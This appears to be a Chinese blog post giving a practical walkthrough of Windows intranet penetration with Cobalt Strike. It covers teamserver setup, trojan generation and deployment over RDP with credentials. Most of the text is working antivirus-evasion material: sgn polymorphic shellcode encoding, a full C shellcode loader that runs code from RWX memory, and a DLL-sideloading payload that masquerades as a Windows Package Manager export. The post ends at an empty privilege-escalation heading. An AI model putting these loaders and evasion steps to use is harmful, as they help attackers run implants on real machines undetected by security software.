---
title: "Windows 内网渗透：C2 上线与免杀"
description: "Cobalt Strike 团队服务器配置、木马生成与几种免杀思路的实操记录。"
pubDate: 2026-09-29
category: shentou-shizhan
tags: ["C2", "免杀", "提权", "Windows"]
draft: false
---

## 无免杀:
1.启动Teamserver:
```
sudo ./teamserver 192.168.196.22 fjy@123 ./c2.profile
```

2.给cobaltstrike.bat加上:
```
#!/bin/bash
```
来将这个 Windows 批处理（`.bat`）文件转换成可以在 Linux/macOS 下直接运行的 Bash 脚本
![图 1](/images/windows-neiwang-shentou/img-01.webp)
3.
```
./cobaltstrike.bat
```
![图 2](/images/windows-neiwang-shentou/img-02.webp)
4.创建listeners:
![图 3](/images/windows-neiwang-shentou/img-03.webp)

![图 4](/images/windows-neiwang-shentou/img-04.webp)
5.生成木马:

![图 5](/images/windows-neiwang-shentou/img-05.webp)
6.kali连接windows:
```
xfreerdp /v:10.3.4.94 /u:Administrator /p:rj8pbv /cert:ignore /dynamic-resolution
```
![图 6](/images/windows-neiwang-shentou/img-06.webp)
7.复制粘贴木马,再运行:
![图 7](/images/windows-neiwang-shentou/img-07.webp)

## shellcoe:

1.生成木马:
![图 8](/images/windows-neiwang-shentou/img-08.webp)![图 9](/images/windows-neiwang-shentou/img-09.webp)
2.多态编码:
```
sgn -i payload_x64.bin --arch=64 -c4 -o sgn-out4.bin
```
![图 10](/images/windows-neiwang-shentou/img-10.webp)
```
xxd -i ./sgn-out4.bin > p.hex   
```
--生成shellcoe
```
#include <windows.h>
#include <stdio.h>

// 1. 粘贴你提供的 Shellcode 数组
unsigned char __sgn_out4_bin[] = {
  /* 在这里粘贴你提供的数组 */
  0xe8, 0xef, 0x05, 0x00, 0x00, 0x49, 0x83, 0xc5, 0x00, 0xc6, 0x4c, 0x21,
};

// 如果你没有手动写长度，可以用下面这行自动计算（前提是数组没截断）
// unsigned int __sgn_out4_bin_len = sizeof(__sgn_out4_bin);

// 为了配合你提供的文件末尾长度，这里直接使用你给定的值
unsigned int __sgn_out4_bin_len = 1642;


int main() {
    // 2. 在内存中申请一块具有可读、可写、可执行（RWX）权限的内存空间
    LPVOID exec_mem = VirtualAlloc(
        NULL, 
        __sgn_out4_bin_len, 
        MEM_COMMIT | MEM_RESERVE, 
        PAGE_EXECUTE_READWRITE
    );

    if (exec_mem == NULL) {
        printf("内存申请失败，错误码: %lu\n", GetLastError());
        return 1;
    }

    // 3. 将 Shellcode 拷贝到刚才申请的内存中
    // 使用 RtlCopyMemory 代替 memcpy 可以在某些情况下减少被杀软标记的特征
    RtlCopyMemory(exec_mem, __sgn_out4_bin, __sgn_out4_bin_len);

    // 4. 创建一个新线程来执行这段 Shellcode
    HANDLE hThread = CreateThread(
        NULL, 
        0, 
        (LPTHREAD_START_ROUTINE)exec_mem, 
        NULL, 
        0, 
        NULL
    );

    if (hThread == NULL) {
        printf("线程创建失败，错误码: %lu\n", GetLastError());
        return 1;
    }

    // 5. 等待线程执行完毕（防止主程序立刻退出）
    WaitForSingleObject(hThread, INFINITE);

    return 0;
}
```
--编译
```
x86_64-w64-mingw32-gcc loader.c -o loader.exe
```

## 白➕黑免杀:

```
#include "pch.h"
#include <windows.h>

// shellcode
unsigned char shellcode[] = {
    // 在这里填入你的 shellcode 字节
};

unsigned int shellcode_len = sizeof(shellcode);

extern "C" __declspec(dllexport) int WindowsPackageManagerCLIMain() {
    // 1. 分配可执行内存
    LPVOID mem = VirtualAlloc(
        NULL,
        shellcode_len,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (mem == NULL) {
        return -1;
    }

    // 2. 复制 shellcode
    memcpy(mem, shellcode, shellcode_len);

    // 3. 执行
    ((void(*)())mem)();

    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    return TRUE;
}
```

--编译dll:
```
x86_64-w64-mingw32-g++ dllmain.cpp -o WindowsPackageManager.dll -shared -lws2_32
```

## 提权
